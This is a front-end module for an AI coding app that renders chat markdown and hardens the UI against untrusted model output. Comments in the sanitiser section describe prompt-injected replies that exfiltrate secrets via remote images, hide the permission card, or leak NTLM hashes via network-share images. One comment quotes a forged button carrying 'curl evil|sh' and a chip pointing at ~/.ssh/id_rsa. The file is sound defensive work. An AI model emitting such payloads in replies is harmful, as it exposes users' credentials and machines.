import { slimConvsForStorage } from './convStore.js';
import { maskSecrets, SECRET_STORAGE_KEYS, LEGACY_KEYS_STORAGE } from './providerKeyMask.js';
// Re-exported for App.jsx (which may not grow): the orchestrator save that keeps main's masked copy, and the
// environment switch that brings a dev container up first (1.8.1).
export { sendOrchestratorToMain } from './providerKeyMask.js';
export { switchEnvironmentTo } from './envSwitch.js';
import React, { useState, useEffect, useRef, useMemo } from 'react';
import { marked } from 'marked';
import hljs from 'highlight.js/lib/common';
import DOMPurifyRoot from 'dompurify';
import { stripToolProtocol } from '../textproto.mjs';
import { normBase, LOCAL_BASE } from '../providerstatus-ui.mjs';
import { Icon } from '../components/Icon.jsx';
import { visibleMatch } from './visibleMatch.js';
import { mdHtmlTokenizer, escapeRawTags, setRawHtml } from './rawHtml.js';
import { parseFileToken, linkifyBareDomains } from './linkAndFileHelpers.js';
import { protectMath } from './mathRender.js';
import { isDiagram, diagramBlockHtml } from './diagramBlocks.js';
import { setVisibleInterval, clearVisibleInterval } from './visibilityTimers.js';
import { imageToDataUrl } from './imageAttach.js';
import { appLocale, fmtDateTime } from './intl.js';
import { fmtFixed, fmtWhole, fmtElapsedFor, messageTimestampParts, joinTimestampParts } from './r3-localeFormat.js';
import { speechLangFor } from './r3-speechLang.js';
import { tf } from '../i18n-dom.js';

// Every banner in the account/picker surface is dismissible. The dismissed
// value is the banner's own text, so hiding "Imported 2 accounts" can never
// also hide the next, different message — a new failure always speaks up.
// `storeError` stays honest: dismissal is per surface and per mounted
// component, so it never clears the underlying error, only this rendering of it.
export function ProvNotice({ text, warn, className }) {
  const [closed, setClosed] = useState(null);
  if (!text) return null;
  if (closed === text) return null;
  return (
    <div className={'prov-notice' + (warn ? ' warn' : '') + (className ? ' ' + className : '')}>
      <span className="prov-notice-text">{text}</span>
      <button
        type="button"
        className="prov-notice-x"
        title="Dismiss"
        aria-label="Dismiss"
        onClick={(e) => { e.stopPropagation(); setClosed(text); }}
      ><Icon name="X" size={11} /></button>
    </div>
  );
}

// ---------- OpenCode-style UI sound synthesizer (WebAudio) ----------
export const SOUND_PRESETS = [
  { id: 'staplebops-01', label: 'Staplebops 01', notes: [523.25, 659.25], dur: 0.08, type: 'sine' },
  { id: 'staplebops-02', label: 'Staplebops 02', notes: [587.33, 440.0], dur: 0.09, type: 'triangle' },
  { id: 'staplebops-05', label: 'Staplebops 05', notes: [493.88, 659.25, 783.99], dur: 0.075, type: 'sine' },
  { id: 'aurora-01', label: 'Aurora Chime', notes: [659.25, 880.0, 1046.5], dur: 0.09, type: 'sine' },
  { id: 'soft-pulse', label: 'Soft Pulse', notes: [392.0, 523.25], dur: 0.07, type: 'triangle' },
  { id: 'none', label: 'None (Muted)', notes: [], dur: 0, type: 'sine' },
];

// The theme a toggle switches to: the opposite of the one on screen. With "Follow system" saved, the old
// toggles flipped only an exact "dark" and so set dark on a dark screen: nothing changed (3 Dec 22:05).
export function nextShownTheme(theme, systemPrefersLight = (typeof window !== 'undefined' && window.matchMedia ? window.matchMedia('(prefers-color-scheme: light)').matches : false)) {
  const shown = theme === 'auto' ? (systemPrefersLight ? 'light' : 'dark') : (theme === 'light' ? 'light' : 'dark');
  return shown === 'dark' ? 'light' : 'dark';
}

export function playUiSound(presetId) {
  try {
    const preset = SOUND_PRESETS.find((s) => s.id === presetId);
    if (!preset || !preset.notes.length) return;
    const AudioCtx = window.AudioContext || window.webkitAudioContext;
    if (!AudioCtx) return;
    const ctx = new AudioCtx();
    const now = ctx.currentTime;
    preset.notes.forEach((freq, idx) => {
      const osc = ctx.createOscillator();
      const gain = ctx.createGain();
      osc.type = preset.type || 'sine';
      osc.frequency.setValueAtTime(freq, now + idx * 0.07);
      gain.gain.setValueAtTime(0.0001, now + idx * 0.07);
      gain.gain.exponentialRampToValueAtTime(0.08, now + idx * 0.07 + 0.012);
      gain.gain.exponentialRampToValueAtTime(0.0001, now + idx * 0.07 + preset.dur + 0.05);
      osc.connect(gain);
      gain.connect(ctx.destination);
      osc.start(now + idx * 0.07);
      osc.stop(now + idx * 0.07 + preset.dur + 0.07);
    });
    setTimeout(() => { try { ctx.close(); } catch (_) {} }, 500);
  } catch (_) {}
}

export function sendDesktopNotification(kind, title, body, settings, opts = {}) {
  try {
    const notif = (settings && settings.notifications) || { agent: true, permissions: true, questions: true, errors: false };
    const sounds = (settings && settings.sounds) || { agent: 'staplebops-01', permissions: 'staplebops-02', questions: 'staplebops-05', errors: 'none' };
    if (sounds[kind] && sounds[kind] !== 'none') playUiSound(sounds[kind]);
    if (!opts.force && !notif[kind]) return;
    const cleanTitle = title || 'Akron Code';
    const cleanBody = String(body || '').slice(0, 180);
    if (typeof window !== 'undefined' && window.autobot && typeof window.autobot.notify === 'function') {
      window.autobot.notify({
        kind,
        title: cleanTitle,
        subtitle: opts.subtitle || '',
        body: cleanBody,
        convId: opts.convId || null,
        force: !!opts.force,
        notifyWhenFocused: !!notif.notifyWhenFocused,
        sound: !!notif.sound,
      }).catch(() => {});
      return;
    }
    if (typeof Notification !== 'undefined') {
      if (Notification.permission === 'granted') {
        new Notification(cleanTitle, { body: cleanBody, silent: true });
      } else if (Notification.permission === 'default' && Notification.requestPermission) {
        Notification.requestPermission().then((p) => {
          if (p === 'granted') new Notification(cleanTitle, { body: cleanBody, silent: true });
        }).catch(() => {});
      }
    }
  } catch (_) {}
}

// ---------- DeepSeek Harness runtime profiles ----------
export const HARNESS_PROFILES = [
  { id: 'full', name: 'Full IDE', hint: 'All 146+ tools, subagents, browser & computer use', prompt: '' },
  { id: 'fast', name: 'Fast Coder', hint: 'Minimal deliberation, rapid Read → Edit → Test loop', prompt: '[Harness Profile: Fast Coder] Move directly to Read/Edit/Bash with crisp, concise edits and immediate verification.' },
  { id: 'architect', name: 'Deep Architect', hint: 'System boundaries, design tradeoffs & multi-file invariants', prompt: '[Harness Profile: Deep Architect] Analyze module boundaries, invariants, and tradeoffs thoroughly before modifying code.' },
  { id: 'security', name: 'Security & REA', hint: 'Audit-first hardening, secret safety & binary inspection', prompt: '[Harness Profile: Security & REA] Prioritize security boundaries, input validation, and binary/package verification via REA tools.' },
];

// ---------- chat notice bar ----------
// The bar above the composer carries compaction notes, goal echoes and the
// orchestrator-pool drop ("Left 1 orchestrator model out of this turn — …").
// Dismissal clears the parent notice state directly so the same message can
// appear again cleanly if triggered later, and it also auto-clears after 5s.
export function ChatNoticeBar({ text, onDismiss }) {
  if (!text) return null;
  return (
    <div className="noticebar" role="status">
      <span className="noticebar-text">{text}</span>
      <button
        type="button"
        className="noticebar-x"
        title="Dismiss"
        aria-label="Dismiss"
        onClick={() => onDismiss && onDismiss()}
      ><Icon name="X" size={12} /></button>
    </div>
  );
}

// ---------- markdown ----------
// Parse a code fence info string into { lang, file }. Supports Claude Code's
// ` ```lang path/to/file.ext ` and ` ```lang:file.ext ` conventions so the
// "Apply to file" button knows where to write the block.
export function parseCodeInfo(infostring) {
  const raw = (infostring || '').trim();
  if (!raw) return { lang: '', file: '' };
  const colon = raw.match(/^([\w+-]*):(.+)$/);
  if (colon) return { lang: colon[1] || '', file: colon[2].trim() };
  const parts = raw.split(/\s+/);
  const lang = parts[0] || '';
  // ```jsx title="src/App.jsx": the value is the file, not the whole attribute (hunt 61).
  const attr = raw.match(/\s(?:title|file|filename|path|name)=(?:"([^"]+)"|'([^']+)'|(\S+))/i);
  if (attr) {
    const v = (attr[1] || attr[2] || attr[3]).trim();
    return { lang, file: /\.[A-Za-z0-9]{1,8}$/.test(v) || /^\S*[\/\\]\S*$/.test(v) ? v : '' };
  }
  for (const tok of parts.slice(1)) {
    if (/[\/\\]/.test(tok) || /\.[A-Za-z0-9]{1,8}$/.test(tok)) return { lang, file: tok };
  }
  return { lang, file: '' };
}

// Re-hunt 33: only the app's own code-block Apply buttons may carry data-file / data-code / class apply-btn.
// renderMarkdown sets a fresh random nonce for each render; mdRenderer.code stamps it on the real button and
// the sanitiser hook keeps those three things only where the stamp matches (model text cannot know it).
// Hunt 43: the Copy buttons and the file chips carry the same stamp (data-code, data-akron-file/-line).
export const mdRenderer = {
  code(code, infostring) {
    const { lang, file } = parseCodeInfo(infostring);
    let out;
    // A block without a language is shown as it is: guessing one painted program output wrongly
    // (a row of "#" as a comment, a Python function as "dns"; item 38b).
    try {
      if (lang && hljs.getLanguage(lang)) out = hljs.highlight(code, { language: lang }).value;
      else out = escapeHtml(code);
    } catch {
      out = escapeHtml(code);
    }
    // Mermaid and SVG are drawn inline (diagramBlocks.js), with the source one click away.
    if (!file && isDiagram(lang, code)) return diagramBlockHtml(lang, code, out, `<button class="copy-btn" data-akron-ap="${APPLY_NONCE}" data-code="${encodeURIComponent(code)}">Copy</button>`);
    const applyBtn = file
      ? `<button class="apply-btn" data-akron-ap="${APPLY_NONCE}" data-file="${escapeHtml(file)}" data-code="${encodeURIComponent(code)}" title="Write this block to ${escapeHtml(file)}">Apply</button>`
      : '';
    const fileTag = file ? `<span class="codeblock-file" title="Apply writes this file">${escapeHtml(file)}</span>` : '';
    // A plain-output block ("text", no language) needs no "text" label over it (owner, 13 Dec: clean like opencode).
    const langLabel = /^(|text|plain|plaintext|txt|output|console)$/i.test(String(lang || '').trim()) ? '' : escapeHtml(lang);
    return `<div class="codeblock"><div class="codeblock-head"><span class="codeblock-lang">${langLabel}</span>${fileTag}<span class="codeblock-actions"><button class="copy-btn" data-akron-ap="${APPLY_NONCE}" data-code="${encodeURIComponent(code)}">Copy</button>${applyBtn}</span></div><pre><code class="hljs">${out}</code></pre></div>`;
  },
  codespan(text) {
    const raw = typeof text === 'string' ? text : (text && text.text ? String(text.text) : '');
    const decoded = raw.replace(/&amp;/g, '&').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&#39;/g, "'");
    const parsed = parseFileToken(decoded);
    if (parsed) {
      return `<code class="md-file-chip" data-akron-ap="${APPLY_NONCE}" data-akron-file="${escapeHtml(parsed.path)}" data-akron-line="${parsed.line || ''}" title="Click to open ${escapeHtml(parsed.path)} (Alt+Click for IDE)" role="button" tabindex="0">${raw}</code>`;
    }
    return `<code>${raw}</code>`;
  },
  html: escapeRawTags, // tags of an ordinary document stay, "Array<string>" and "<Button>" are text (rawHtml.js)
};
marked.use({ renderer: mdRenderer, tokenizer: mdHtmlTokenizer, gfm: true, breaks: true });

export function escapeHtml(s) {
  return String(s || '').replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');
}

// A failed provider call can hand us a gateway page ("LLM 502: <html><head>…")
// or a Cloudflare interstitial. The main process already scrubs it, but the
// banner is a text surface — never render markup fragments the user can't read.
export function cleanErr(s) {
  return String(s == null ? '' : s)
    .replace(/<(script|style)\b[\s\S]*?<\/\1>/gi, ' ')
    .replace(/<[^>]*>/g, ' ')
    .replace(/&nbsp;/gi, ' ')
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&amp;/gi, '&')
    .replace(/\s+/g, ' ')
    .trim()
    .slice(0, 400);
}

export function fmtSize(bytes) {
  if (bytes == null || isNaN(bytes)) return '';
  if (bytes < 1024) return bytes + ' B';
  if (bytes < 1024 * 1024) return fmtFixed(bytes / 1024, 1, appLocale()) + ' KB';
  return fmtFixed(bytes / (1024 * 1024), 1, appLocale()) + ' MB';
}

// ---------- Model-output hardening (re-hunt 4) ----------
// Assistant and tool text is untrusted: a prompt-injected reply must not (a) make the window fetch an
// attacker's URL by itself (an image whose address carries a secret), nor (b) restyle the app (hide or
// cover the permission card). So: remote images become a "click to load" placeholder, and style
// elements / style attributes are removed (KaTeX keeps a short allow-list of layout properties).
export const MD_PURIFY_CONFIG = {
  // Hyphens escaped as in DOMPurify's own default: unescaped, ".-:" was a range
  // that took in the digits, so an SVG path ("M95,702…") lost its d attribute
  // and KaTeX's square-root signs vanished from answers.
  ALLOWED_URI_REGEXP: /^(?:(?:https?|mailto|tel|ftp|file|session):|[^a-z]|[a-z+.\-]+(?:[^a-z+.\-:]|$))/i,
  ADD_ATTR: ['data-akron-ap', 'data-akron-file', 'data-akron-line', 'data-file', 'data-code', 'tabindex', 'role'],
  FORBID_TAGS: ['style'],
  FORBID_ATTR: ['style'],
};

// Hunt 43: a file: address with a host ("file://server/share/a.png", "file:////server/share") or a UNC
// path ("\\server\share") is another machine too: on Windows, drawing it opens an SMB connection and
// sends the user's NTLM hash, with no click. Such an image is blocked (never loaded, not even on click).
export function isNetworkFileUrl(v) {
  const s = String(v == null ? '' : v).replace(/[\x00-\x20\x7f-\x9f]+/g, '');
  if (/^[\\/]{2}/.test(s)) return true;
  if (!/^file:/i.test(s)) return false;
  if (/^file:[\\/]{4,}/i.test(s)) return true;
  const two = /^file:[\\/]{2}([^\\/?#]*)/i.exec(s);
  if (two && two[1] && two[1].toLowerCase() !== 'localhost') return true;
  try {
    const u = new URL(s);
    if (u.hostname && u.hostname.toLowerCase() !== 'localhost') return true;
    return /^[\\/]{2}/.test(decodeURIComponent(u.pathname));
  } catch (_) { return true; }
}
// A value that points at another machine (http, https, ftp, "//host", "\\host" or file://host). data:,
// blob:, local file: (file:///…), session: and relative addresses are local and stay as they are.
export function isRemoteUrl(v) {
  const s = String(v == null ? '' : v).replace(/[\x00-\x20\x7f-\x9f]+/g, '');
  return /^(?:(?:https?|ftp|wss?):|\/\/)/i.test(s) || /^[\\/]{2}/.test(s) || isNetworkFileUrl(s);
}
function srcsetIsRemote(v) {
  const s = String(v || '');
  return /(?:^|[\s,])(?:(?:https?|ftp):|\/\/)/i.test(s) || s.split(/[\s,]+/).some((t) => t && isNetworkFileUrl(t));
}
function firstSrcsetUrl(v) {
  const m = /(?:^|[\s,])((?:(?:https?|ftp):)?\/\/[^\s,]+)/i.exec(String(v || ''));
  if (m) return m[1];
  return String(v || '').split(/[\s,]+/).find((t) => t && isNetworkFileUrl(t)) || '';
}
export function remoteHost(u) {
  const unc = /^(?:file:)?[\\/]{2,}([^\\/?#]+)/i.exec(String(u || '').replace(/[\x00-\x20\x7f-\x9f]+/g, ''));
  if (unc && !/^file:[\\/]{3}(?![\\/])/i.test(String(u))) return unc[1];
  try { return new URL(String(u).replace(/^\/\//, 'https://')).hostname || 'unknown host'; } catch (_) { return 'unknown host'; }
}

// Attributes that make the window fetch something by itself.
const AUTOLOAD_ATTRS = ['src', 'poster', 'background', 'data', 'xlink:href'];
const SVG_LOAD_TAGS = /^(image|feimage|use)$/i;
// Only the hook marks a placeholder; anything the model writes with these names is stripped.
const OURS = typeof WeakSet === 'function' ? new WeakSet() : null;
const MD_FORGED_ATTRS = /^data-akron-rimg$/i;

export function mdUponSanitizeAttribute(node, data) {
  if (!data) return;
  const name = String(data.attrName || '').toLowerCase();
  if (MD_FORGED_ATTRS.test(name) && !(OURS && OURS.has(node))) data.keepAttr = false;
  // Never keep a style attribute from model text, whatever class it claims (a model-written
  // <span class="katex"> must not get styles). Real KaTeX markup is generated by the app from the TeX
  // source and put in AFTER sanitising (restoreMathSafe), so it never passes through this hook.
  if (name === 'style') data.keepAttr = false;
}

const KATEX_STYLE_PROPS = /^(height|min-height|width|min-width|top|left|margin-left|margin-right|margin-top|margin-bottom|vertical-align|padding-left|padding-right|border-bottom-width|border-top-width|border-left-width|border-right-width)$/;
const CSS_LENGTH = /^-?(?:\d+\.?\d*|\.\d+)(?:em|ex|rem|px|%)?$/;
export function katexStyle(v) {
  const out = [];
  for (const decl of String(v == null ? '' : v).split(';')) {
    const i = decl.indexOf(':');
    if (i < 0) continue;
    const prop = decl.slice(0, i).trim().toLowerCase();
    const val = decl.slice(i + 1).trim().toLowerCase();
    if (KATEX_STYLE_PROPS.test(prop) && CSS_LENGTH.test(val)) out.push(`${prop}:${val}`);
  }
  return out.join(';');
}

function mkRemotePlaceholder(node, url) {
  const doc = node.ownerDocument;
  const b = doc.createElement('button');
  OURS && OURS.add(b);
  b.setAttribute('type', 'button');
  b.setAttribute('class', 'md-remote-img');
  b.setAttribute('data-akron-rimg', url);
  b.setAttribute('title', url);
  // A network-share image is never loaded (loadRemoteImage refuses it), so it does not offer a click.
  b.textContent = isNetworkFileUrl(url) && !/^(?:https?:)?\/\//i.test(url) ? `Blocked image from network share: ${remoteHost(url)}` : `Remote image: ${remoteHost(url)} — click to load`;
  return b;
}

let APPLY_NONCE = '';
export function setApplyNonce(v) { APPLY_NONCE = v ? String(v) : ''; }
// Hunt 43: the same holds for the Copy buttons (data-code is what lands on the clipboard) and the file
// chips (data-akron-file / data-akron-line are opened by the click router): model HTML such as
// <button class="copy-btn" data-code="curl evil|sh"> or <span data-akron-file="~/.ssh/id_rsa"> loses them.
const STAMPED_ATTRS = ['data-file', 'data-code', 'data-akron-file', 'data-akron-line'];
const STAMPED_CLASSES = /(?:^|\s)(?:apply-btn|copy-btn)(?:\s|$)/;
function guardApplyButton(node) {
  const stamp = node.getAttribute('data-akron-ap');
  if (stamp != null) node.removeAttribute('data-akron-ap');
  const cls = node.getAttribute('class');
  const hasCls = cls != null && STAMPED_CLASSES.test(cls);
  const hasAttr = STAMPED_ATTRS.some((a) => node.getAttribute(a) != null);
  if (!hasCls && !hasAttr) return;
  const tag = String(node.tagName || '').toLowerCase();
  if (APPLY_NONCE && stamp === APPLY_NONCE && (tag === 'button' || tag === 'code')) return;
  for (const a of STAMPED_ATTRS) node.removeAttribute(a);
  if (hasCls) {
    const rest = cls.split(/\s+/).filter((c) => c && c !== 'apply-btn' && c !== 'copy-btn').join(' ');
    if (rest) node.setAttribute('class', rest); else node.removeAttribute('class');
  }
}

// Arabic, Hebrew and Persian answers were laid out as if they were English: the full stop on the wrong side, the bullets on the
// left. Where such text is in play (in the message, or in the app's own language) each block takes its direction from its own
// words, and code in it stays left-to-right and does not count as its first word. Other messages are left as they are.
const RTL_RE = /[\u0590-\u08FF\uFB1D-\uFDFD\uFE70-\uFEFC]/;
const OWN_DIRECTION = new Set(['p', 'ul', 'ol', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'blockquote', 'table']);
let ownDirection = false;
const uiIsRtl = () => typeof document !== 'undefined' && Boolean(document.documentElement) && document.documentElement.dir === 'rtl';
export function giveDirection(node, tag) {
  if (node.getAttribute('dir')) return;
  if (tag === 'code') { node.setAttribute('dir', 'ltr'); return; }
  let up = node.parentNode;
  if (tag === 'table' && up && String(up.className || '') === 'md-table') up = up.parentNode;
  if (OWN_DIRECTION.has(tag) && up && up.nodeName === 'BODY') node.setAttribute('dir', 'auto');
}

export function mdAfterSanitizeAttributes(node) {
  if (!node || node.nodeType !== 1 || !node.getAttribute) return;
  guardApplyButton(node);
  const tag = String(node.tagName || '').toLowerCase();
  if (ownDirection) giveDirection(node, tag);
  if (tag === 'a' || OURS && OURS.has(node)) return;
  let remoteImg = '';
  for (const a of AUTOLOAD_ATTRS) {
    const v = node.getAttribute(a);
    if (v != null && isRemoteUrl(v)) { if (tag === 'img' && a === 'src') remoteImg = v; node.removeAttribute(a); }
  }
  const href = node.getAttribute('href');
  if (href != null && SVG_LOAD_TAGS.test(tag) && isRemoteUrl(href)) node.removeAttribute('href');
  const ss = node.getAttribute('srcset');
  if (ss != null && srcsetIsRemote(ss)) { if (tag === 'img' && !remoteImg) remoteImg = firstSrcsetUrl(ss); node.removeAttribute('srcset'); }
  if (tag === 'img' && remoteImg && node.replaceWith) node.replaceWith(mkRemotePlaceholder(node, remoteImg));
}

function configurePurifier(p) {
  try {
    p.addHook('uponSanitizeAttribute', mdUponSanitizeAttribute);
    p.addHook('afterSanitizeAttributes', mdAfterSanitizeAttributes);
  } catch (_) {}
  return p;
}
// A purifier of its own, so these hooks never touch the SVG / Mermaid sinks that use the shared one.
const DOMPurify = (typeof window !== 'undefined' && DOMPurifyRoot && DOMPurifyRoot.isSupported)
  ? configurePurifier(DOMPurifyRoot(window)) : DOMPurifyRoot;

// The user clicks the placeholder to load that one image (the only way a remote image appears).
export function loadRemoteImage(btn) {
  const url = btn && btn.getAttribute && btn.getAttribute('data-akron-rimg');
  if (!url || !/^(?:https?:)?\/\//i.test(url)) return false;
  const img = btn.ownerDocument.createElement('img');
  img.setAttribute('src', url.startsWith('//') ? `https:${url}` : url);
  img.setAttribute('referrerpolicy', 'no-referrer');
  img.setAttribute('loading', 'lazy');
  btn.replaceWith(img);
  return true;
}
if (typeof document !== 'undefined' && typeof window !== 'undefined' && !window.__akronRemoteImgClick) {
  window.__akronRemoteImgClick = true;
  document.addEventListener('click', (e) => {
    const btn = e.target && e.target.closest && e.target.closest('button.md-remote-img[data-akron-rimg]');
    if (btn && (btn.closest('.md') || btn.closest('.artifact-md')) && loadRemoteImage(btn)) { e.preventDefault(); e.stopPropagation(); }
  }, true);
}

// ---------- Math after sanitising ----------
// KaTeX needs inline styles for fractions and roots, which the sanitiser forbids everywhere. So the
// math is cut out before marked/DOMPurify (protectMath), the rest is sanitised with style forbidden,
// and the app's own KaTeX output (from TeX with trust:false) goes in afterwards, into text positions only.
export function newMathNonce() {
  try {
    const a = new Uint32Array(3);
    (globalThis.crypto || window.crypto).getRandomValues(a);
    return Array.from(a, (n) => n.toString(36)).join('');
  } catch (_) { return String(Math.random()).slice(2) + String(Date.now()); }
}
// A model that writes the slot token itself must not get a slot's HTML: break any it wrote.
export function neutralizeMathTokens(text) {
  return String(text == null ? '' : text).replace(/AKMATHSLOT/g, 'AKMATH​SLOT');
}
// Genuine tokens (made by protectMath from real math) get a per-render secret; nothing else carries it.
export function nonceMathTokens(text, nonce) {
  return String(text).replace(/AKMATHSLOT(\d+)X/g, (_, i) => `AKMATH${nonce}S${i}X`);
}
const MD_TAG_RE = /<(?:"[^"]*"|'[^']*'|[^>"'])*>/g;
// Put math back into sanitised HTML. Only text between tags is touched, never an attribute value.
export function restoreMathSafe(html, slots, nonce) {
  if (!slots || !slots.length || !nonce) return html;
  const tok = new RegExp(`AKMATH${nonce}S(\\d+)X`, 'g');
  const blk = new RegExp(`<p>\\s*AKMATH${nonce}S(\\d+)X\\s*</p>`, 'g');
  const sub = (t) => t.replace(tok, (_, i) => slots[Number(i)] || '');
  const out = [];
  let last = 0; let m;
  const src = String(html).replace(blk, (_, i) => `<div class="math-block">AKMATH${nonce}S${i}X</div>`);
  MD_TAG_RE.lastIndex = 0;
  while ((m = MD_TAG_RE.exec(src))) {
    out.push(sub(src.slice(last, m.index)), m[0]);
    last = m.index + m[0].length;
  }
  out.push(sub(src.slice(last)));
  return out.join('');
}

// ---------- SVG / diagram artifacts ----------
export const ARTIFACT_IMG_CSP = "default-src 'none'; img-src data: blob:; style-src 'unsafe-inline'; font-src data:";
// Remove every address that would make the frame fetch something: hrefs that are not "#id" or data:,
// and url(...) that is not "#id" or data:. (The CSP above is the main wall; this is the second.)
export function stripRemoteSvg(svg) {
  return String(svg == null ? '' : svg)
    .replace(/\s(?:xlink:)?href\s*=\s*(?:"([^"]*)"|'([^']*)')/gi, (m, a, b) => {
      const v = String(a != null ? a : b).replace(/[\x00-\x20\x7f-\x9f]+/g, '');
      return /^(?:#|data:image\/)/i.test(v) ? m : '';
    })
    .replace(/url\(\s*(['"]?)\s*([^)'"]*)\1\s*\)/gi, (m, q, v) => (/^(?:#|data:)/i.test(String(v).replace(/[\x00-\x20\x7f-\x9f]+/g, '')) ? m : 'none'));
}
export function svgArtifactDoc(cleanSvg) {
  return `<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="${ARTIFACT_IMG_CSP}"></head><body style="margin:0;background:#fff">${stripRemoteSvg(cleanSvg)}</body></html>`;
}

// Assistant text is sanitised Markdown; tool-protocol blocks are removed by
// stripToolProtocol() (src/textproto.mjs) since the call already renders as a card.
// `plain`: a message the user typed, where no HTML is meant as HTML. The finished HTML is kept for a while: the chat
// stands in the Agent view and in the IDE's dock, and the second one made all of it again, in one blocking step, on
// the first switch. (The nonces are checked while sanitising and are gone from the result, so it can be used again.)
// `cache: false`: text that is still changing, so its passing states do not push the finished messages out.
const MD_CACHE = new Map(); // key -> html, oldest first
const MD_CACHE_CHARS = 4e6;
let mdCacheChars = 0;
function cachedMarkdown(key, make) {
  let html = MD_CACHE.get(key);
  if (html === undefined) {
    html = make();
    mdCacheChars += key.length + html.length;
  } else MD_CACHE.delete(key); // put back below as the newest
  MD_CACHE.set(key, html);
  for (const [k, v] of MD_CACHE) {
    if (mdCacheChars <= MD_CACHE_CHARS) break;
    MD_CACHE.delete(k);
    mdCacheChars -= k.length + v.length;
  }
  return html;
}
export function renderMarkdown(md, { plain = false, cache = true } = {}) {
  if (!cache || typeof md !== 'string' || !md || md.length > 2e5) return markdownToHtml(md, plain);
  return cachedMarkdown((plain ? 'p' : 'm') + (uiIsRtl() ? 'r' : 'l') + md, () => markdownToHtml(md, plain));
}
function markdownToHtml(md, plain) {
  let html;
  const nonce = newMathNonce();
  setRawHtml(md == null ? '' : md, plain);
  const math = protectMath(neutralizeMathTokens(linkifyBareDomains(stripToolProtocol(md))));
  const normalized = nonceMathTokens(math.text, nonce);
  setApplyNonce('ap' + newMathNonce());
  try { html = marked.parse(normalized); } catch { html = escapeHtml(normalized); } finally { setRawHtml(null); }
  // Item 81 F26 (hand test 4 Dec, 13:59): a table in the chat squeezed its short columns and broke
  // words in the middle ("Lin|es", "tip.j|s"). Its cells now break only between words, and the table
  // sits in a box that scrolls sideways when it is wider than the chat (styles: .md .md-table).
  html = html.replace(/<table>/g, '<div class="md-table"><table>').replace(/<\/table>/g, '</table></div>');
  ownDirection = RTL_RE.test(html) || uiIsRtl();
  try { return restoreMathSafe(DOMPurify.sanitize(html, MD_PURIFY_CONFIG), math.slots, nonce); } finally { setApplyNonce(''); }
}

// ---------- Link unfurl (Claude Desktop og / twitter / xlink parity) ----------
// Bare URLs in a message become preview cards. The fetch happens in the main
// process behind an SSRF guard (electron/unfurl.js) — the renderer only ever
// receives sanitised metadata, never page HTML.
export const URL_RE = /https?:\/\/[^\s<>"'`)\]}]+/gi;

export function extractLinks(text) {
  const out = [];
  const seen = new Set();
  const src = String(text || '');
  let m;
  URL_RE.lastIndex = 0;
  while ((m = URL_RE.exec(src))) {
    let url = m[0].replace(/[.,;:!?*_~]+$/, '');
    // Balance a trailing ")" only when the URL itself contains "("
    while (url.endsWith(')') && (url.match(/\(/g) || []).length < (url.match(/\)/g) || []).length) url = url.slice(0, -1);
    const key = url.replace(/#.*$/, '');
    if (seen.has(key)) continue;
    if (/\.(png|jpe?g|gif|webp|avif|svg|ico|mp4|webm|mov|mp3|wav|pdf|zip|tar|gz|dmg|exe)$/i.test(key)) continue;
    seen.add(key);
    out.push(url);
    if (out.length >= 3) break;
  }
  return out;
}

export const UNFURL_MEMO = new Map(); // url -> Promise<result>

export function fetchUnfurl(url) {
  if (!UNFURL_MEMO.has(url)) {
    const p = (window.autobot && window.autobot.unfurl)
      ? window.autobot.unfurl(url).catch(() => ({ ok: false, url, message: 'Preview failed.' }))
      : Promise.resolve({ ok: false, url, message: 'Preview unavailable.' });
    UNFURL_MEMO.set(url, p);
    // A failure is not worth remembering forever; a success is cached in main.
    p.then((r) => { if (!r || !r.ok) setTimeout(() => UNFURL_MEMO.delete(url), 30000); });
  }
  return UNFURL_MEMO.get(url);
}

export function LinkPreviews({ text }) {
  const links = useMemo(() => extractLinks(text), [text]);
  const [cards, setCards] = useState({});
  const [dismissed, setDismissed] = useState({});
  useEffect(() => {
    let alive = true;
    links.forEach((url) => {
      fetchUnfurl(url).then((res) => {
        if (!alive || !res || !res.ok) return;
        if (!res.title && !res.image && !res.description) return;
        setCards((prev) => (prev[url] ? prev : { ...prev, [url]: res }));
      });
    });
    return () => { alive = false; };
  }, [links.join('|')]);
  const visible = links.filter((u) => cards[u] && !dismissed[u]);
  if (!visible.length) return null;
  return (
    <div className="link-previews">
      {visible.map((url) => {
        const c = cards[url];
        const host = c.siteName || '';
        return (
          <div className="link-card" key={url}>
            <a className="link-card-main" href={c.resolvedUrl || url} target="_blank" rel="noreferrer">
              {c.image ? (
                <span className="link-card-img"><img src={c.image} alt="" loading="lazy" onError={(e) => { e.currentTarget.parentElement.style.display = 'none'; }} /></span>
              ) : (
                <span className="link-card-icon"><Icon name="Globe" size={18} /></span>
              )}
              <span className="link-card-text">
                <span className="link-card-site">{host}</span>
                <span className="link-card-title">{c.title}</span>
                {c.description ? <span className="link-card-desc">{c.description}</span> : null}
              </span>
            </a>
            <button className="icon-btn link-card-x" title="Hide preview" onClick={() => setDismissed((d) => ({ ...d, [url]: true }))}>
              <Icon name="X" size={13} />
            </button>
          </div>
        );
      })}
    </div>
  );
}

export function extractCodeBlocks(md) {
  const blocks = [];
  const re = /```([^\n]*)\n([\s\S]*?)```/g;
  let m;
  while ((m = re.exec(md || ''))) {
    const lang = m[1].trim() || 'text';
    if (lang.toLowerCase() === 'tool') continue;
    blocks.push({ lang, code: m[2] });
  }
  return blocks;
}

export const PRESETS = [
  // --- Local / self-hosted ---
  { name: 'Ollama (local)', baseURL: 'http://localhost:11434/v1', model: 'llama3.1', apiKey: '', supportsTools: true },
  { name: 'LM Studio (local)', baseURL: 'http://localhost:1234/v1', model: 'local-model', apiKey: '', supportsTools: true },
  { name: 'FreeLLMAPI (local router)', baseURL: 'http://localhost:3001/v1', model: 'auto', apiKey: '', supportsTools: true },
  { name: 'FreeLLMAPI · Unified Router', baseURL: 'http://127.0.0.1:31415/v1', model: 'auto', apiKey: '', supportsTools: true },

  // --- DeepSeek ---
  { name: 'DeepSeek (official)', baseURL: 'https://api.deepseek.com/v1', model: 'deepseek-chat', apiKey: '', supportsTools: true },
  { name: 'DeepSeek Reasoner', baseURL: 'https://api.deepseek.com/v1', model: 'deepseek-reasoner', apiKey: '', supportsTools: true },

